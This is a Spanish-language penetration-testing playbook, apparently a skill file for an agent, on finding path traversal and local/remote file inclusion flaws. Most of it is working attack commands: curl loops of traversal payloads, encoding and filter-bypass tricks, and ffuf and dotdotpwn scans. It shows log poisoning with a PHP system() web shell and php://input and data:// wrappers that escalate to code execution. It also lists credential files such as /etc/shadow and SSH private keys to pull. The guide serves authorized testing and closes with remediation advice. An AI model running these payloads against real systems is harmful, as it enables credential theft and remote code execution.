---
name: performing-directory-traversal-testing
description: Prueba aplicaciones web para detectar vulnerabilidades de path traversal y Local/Remote File Inclusion
  mediante la manipulación de parámetros de rutas de archivos, la aplicación de técnicas de codificación y evasión de filtros,
  la automatización del descubrimiento con ffuf y dotdotpwn, y la lectura de archivos de alto valor
  o la consecución de ejecución de código. Utiliza esta guía durante pruebas de penetración autorizadas de funcionalidades
  de descarga, visualización o inclusión de archivos, o al evaluar API que aceptan nombres de archivo o
  rutas de archivo como parámetros.
domain: cybersecurity
subdomain: web-application-security
tags:
- penetration-testing
- directory-traversal
- path-traversal
- lfi
- owasp
- web-security
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
---

# Realización de pruebas de recorrido de directorios

## Cuándo utilizarlo

- Durante pruebas de penetración autorizadas cuando la aplicación gestiona rutas de archivos en parámetros de URL o cuerpos de solicitudes
- Al probar funcionalidades de descarga, visualización o inclusión de archivos
- Para evaluar vulnerabilidades de inclusión de archivos local (LFI) y de inclusión de archivos remota (RFI)
- Al evaluar motores de plantillas, sistemas de registro o generadores de informes que hacen referencia a archivos
- Durante evaluaciones de seguridad de API que aceptan nombres o rutas de archivos como parámetros

## Requisitos previos

- **Autorización**: Acuerdo escrito de pruebas de penetración para el objetivo
- **Burp Suite Professional**: Para interceptar y modificar parámetros de rutas de archivos
- **ffuf**: Para realizar fuzzing de parámetros de rutas de archivos con cargas útiles de recorrido
- **dotdotpwn**: Fuzzer automatizado de recorrido de directorios (`apt install dotdotpwn`)
- **SecLists**: Listas de palabras de cargas útiles de recorrido de la colección de Daniel Miessler
- **curl**: Para probar manualmente cargas útiles de recorrido

## Flujo de trabajo

### Paso 1: Identificar parámetros de rutas de archivos

Busca puntos finales de la aplicación que hagan referencia a archivos mediante parámetros.

```bash
# Common file-handling patterns to look for:
# /download?file=report.pdf
# /view?page=about.html
# /api/files?path=documents/invoice.pdf
# /template?name=header.html
# /include?module=sidebar
# /image?src=photos/avatar.jpg
# /export?format=csv&template=default

# In Burp Suite, search proxy history for file-related parameters
# Filter by parameter names: file, path, page, template, include,
# module, src, doc, document, folder, dir, name, filename

# Test with a known valid file to establish baseline
curl -s "https://target.example.com/download?file=report.pdf" -o /dev/null -w "%{http_code} %{size_download}"

# Try referencing a file that shouldn't be accessible
curl -s "https://target.example.com/download?file=../../../etc/passwd"
```

### Paso 2: Probar cargas útiles básicas de recorrido de directorios

Intenta salir del directorio previsto y leer archivos sensibles.

```bash
# Linux traversal payloads
PAYLOADS=(
  "../../../etc/passwd"
  "../../../../etc/passwd"
  "../../../../../etc/passwd"
  "../../../../../../etc/passwd"
  "../../../../../../../etc/passwd"
  "..%2f..%2f..%2fetc%2fpasswd"
  "..%252f..%252f..%252fetc%252fpasswd"
  "%2e%2e/%2e%2e/%2e%2e/etc/passwd"
  "....//....//....//etc/passwd"
  "..;/..;/..;/etc/passwd"
)

for payload in "${PAYLOADS[@]}"; do
  echo -n "Testing: $payload -> "
  response=$(curl -s "https://target.example.com/download?file=$payload")
  if echo "$response" | grep -q "root:"; then
    echo "VULNERABLE"
  else
    echo "Blocked"
  fi
done

# Windows traversal payloads
WIN_PAYLOADS=(
  "..\..\..\windows\win.ini"
  "..%5c..%5c..%5cwindows%5cwin.ini"
  "..\/..\/..\/windows/win.ini"
  "....\\....\\....\\windows\\win.ini"
)

for payload in "${WIN_PAYLOADS[@]}"; do
  echo -n "Testing: $payload -> "
  curl -s "https://target.example.com/download?file=$payload" | head -c 100
  echo
done
```

### Paso 3: Aplicar técnicas de codificación y evasión de filtros

Utiliza diversos esquemas de codificación para eludir los filtros de validación de entradas.

```bash
# URL encoding bypass
curl -s "https://target.example.com/download?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"

# Double URL encoding
curl -s "https://target.example.com/download?file=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd"

# UTF-8 encoding
curl -s "https://target.example.com/download?file=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd"

# Null byte injection (PHP < 5.3.4)
curl -s "https://target.example.com/download?file=../../../etc/passwd%00.pdf"

# Path truncation (Windows)
# Exceeding MAX_PATH (260 chars) to bypass extension checks
LONG_PATH="../../../etc/passwd"
for i in $(seq 1 200); do LONG_PATH="${LONG_PATH}/."; done
curl -s "https://target.example.com/download?file=$LONG_PATH"

# Case manipulation (Windows)
curl -s "https://target.example.com/download?file=..\..\..\..\WiNdOwS\win.ini"

# Dot-dot-slash variations
curl -s "https://target.example.com/download?file=....//....//....//etc/passwd"
curl -s "https://target.example.com/download?file=....//../../../etc/passwd"

# Using absolute path (if filter only blocks relative traversal)
curl -s "https://target.example.com/download?file=/etc/passwd"
```

### Paso 4: Automatizar con ffuf y dotdotpwn

Utiliza herramientas automatizadas para realizar pruebas exhaustivas de recorrido.

```bash
# ffuf with traversal payload list
ffuf -u "https://target.example.com/download?file=FUZZ" \
  -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -mc 200 \
  -fs 0 \
  -t 20 -rate 50 \
  -o traversal-results.json -of json

# dotdotpwn for systematic traversal testing
dotdotpwn -m http-url \
  -u "https://target.example.com/download?file=TRAVERSAL" \
  -k "root:" \
  -o /tmp/dotdotpwn-results.txt \
  -d 8 -t 200

# Burp Intruder approach:
# 1. Send request to Intruder
# 2. Mark the file parameter value as insertion point
# 3. Load LFI payload list from SecLists
# 4. Add Grep Match rules for: "root:", "[extensions]", "for 16-bit"
# 5. Start attack and review matches
```

### Paso 5: Probar la inclusión de archivos local (LFI) para lograr ejecución de código

Si se confirma la LFI, intenta escalar a ejecución remota de código.

```bash
# PHP LFI to RCE via log poisoning
# Step 1: Inject PHP code into access log
curl -s -A "<?php system(\$_GET['cmd']); ?>" \
  "https://target.example.com/"

# Step 2: Include the log file via LFI
curl -s "https://target.example.com/page?file=../../../var/log/apache2/access.log&cmd=id"

# PHP wrapper for file read (base64 encode to avoid parsing)
curl -s "https://target.example.com/page?file=php://filter/convert.base64-encode/resource=config.php"

# PHP wrapper for code execution
curl -s -X POST \
  -d "<?php system('id'); ?>" \
  "https://target.example.com/page?file=php://input"

# PHP data wrapper
curl -s "https://target.example.com/page?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg=="

# Include /proc/self/environ (if readable)
curl -s -A "<?php phpinfo(); ?>" \
  "https://target.example.com/page?file=../../../proc/self/environ"

# Session file inclusion
# Write PHP code into session via another parameter
# Then include: /tmp/sess_<PHPSESSID>
```

### Paso 6: Leer archivos de alto valor

Dirige la búsqueda a archivos de configuración y credenciales sensibles.

```bash
# Linux high-value files
HIGH_VALUE_LINUX=(
  "/etc/passwd"
  "/etc/shadow"
  "/etc/hosts"
  "/etc/hostname"
  "/proc/self/environ"
  "/proc/self/cmdline"
  "/var/www/html/.env"
  "/var/www/html/config.php"
  "/var/www/html/wp-config.php"
  "/home/user/.ssh/id_rsa"
  "/home/user/.bash_history"
  "/root/.bash_history"
  "/var/log/auth.log"
)

for file in "${HIGH_VALUE_LINUX[@]}"; do
  traversal="../../../../../../..$file"
  echo -n "$file: "
  response=$(curl -s "https://target.example.com/download?file=$traversal")
  if [ ${#response} -gt 10 ]; then
    echo "READABLE (${#response} bytes)"
  else
    echo "Not accessible"
  fi
done

# Windows high-value files
HIGH_VALUE_WIN=(
  "C:\\Windows\\win.ini"
  "C:\\Windows\\System32\\drivers\\etc\\hosts"
  "C:\\inetpub\\wwwroot\\web.config"
  "C:\\Users\\Administrator\\.ssh\\id_rsa"
  "C:\\xampp\\apache\\conf\\httpd.conf"
  "C:\\xampp\\mysql\\data\\mysql\\user.MYD"
)
```

## Conceptos clave

| Concepto | Descripción |
|---------|-------------|
| **Directory Traversal** | Uso de secuencias `../` para navegar a directorios principales y acceder a archivos fuera de la ruta prevista |
| **Local File Inclusion (LFI)** | Inclusión en el servidor de archivos locales, que puede conducir a la ejecución de código |
| **Remote File Inclusion (RFI)** | Inclusión de archivos desde URL externas (requiere `allow_url_include=On` en PHP) |
| **Null Byte Injection** | Uso de `%00` para truncar rutas de archivos y eludir comprobaciones de extensiones en versiones antiguas de PHP |
| **PHP Wrappers** | Protocolos como `php://filter`, `php://input`, `data://` para leer y ejecutar archivos |
| **Log Poisoning** | Inyección de código en archivos de registro y posterior inclusión mediante LFI para lograr ejecución de código |
| **Path Canonicalization** | Proceso de resolver rutas relativas en rutas absolutas, que puede explotarse |

## Herramientas y sistemas

| Herramienta | Propósito |
|------|---------|
| **Burp Suite Professional** | Interceptación de solicitudes e Intruder para probar cargas útiles automáticamente |
| **ffuf** | Fuzzing rápido con listas de palabras de LFI/recorrido |
| **dotdotpwn** | Fuzzer especializado en recorrido de directorios con múltiples patrones de recorrido |
| **LFISuite** | Herramienta automatizada de explotación de LFI con múltiples técnicas |
| **SecLists** | Listas de palabras completas que incluyen cargas útiles de LFI y patrones de recorrido |
| **Kadimus** | Herramienta de análisis y explotación de LFI |

## Escenarios comunes

### Escenario 1: Recorrido en descarga de archivos
Un punto final de descarga de documentos en `/download?file=report.pdf` no valida el parámetro de archivo. Al reemplazar el valor por `../../../etc/passwd`, devuelve el archivo de contraseñas del servidor.

### Escenario 2: LFI de plantilla a RCE
Una aplicación PHP incluye plantillas mediante `?page=home`. Al envenenar el registro de acceso de Apache con código PHP en la cabecera User-Agent y luego incluir el archivo de registro, el atacante logra ejecución remota de código.

### Escenario 3: Recorrido de ruta de imagen
Un servicio de redimensionamiento de imágenes acepta `?src=images/photo.jpg`. La aplicación elimina `../` una vez, pero no repite el proceso, por lo que `....//....//etc/passwd` elude el filtro.

### Escenario 4: Fuga de configuración de Windows IIS
Una aplicación .NET sirve archivos mediante `?path=docs\manual.pdf`. Al recorrer hasta `..\..\web.config`, expone el archivo de configuración de IIS que contiene cadenas de conexión a bases de datos.

## Formato de salida

```
## Directory Traversal Finding

**Vulnerability**: Path Traversal / Local File Inclusion
**Severity**: High (CVSS 8.6)
**Location**: GET /download?file=../../../etc/passwd
**OWASP Category**: A01:2021 - Broken Access Control

### Reproduction Steps
1. Navigate to https://target.example.com/download?file=report.pdf
2. Replace file parameter: ?file=../../../etc/passwd
3. Server returns contents of /etc/passwd

### Files Retrieved
| File | Impact |
|------|--------|
| /etc/passwd | User enumeration (42 accounts) |
| /var/www/html/.env | Database credentials exposed |
| /home/deploy/.ssh/id_rsa | SSH private key recovered |
| /proc/self/environ | Environment variables with API keys |

### Filter Bypass Required
Original `../` stripped by filter. Successful bypass: `....//....//....//etc/passwd`

### Recommendation
1. Use an allowlist of permitted file names rather than accepting arbitrary paths
2. Resolve the canonical path and verify it stays within the intended directory
3. Run the web server with minimal file system permissions
4. Remove sensitive files from web-accessible directories
5. Disable PHP wrappers (allow_url_include, allow_url_fopen) if not required
```
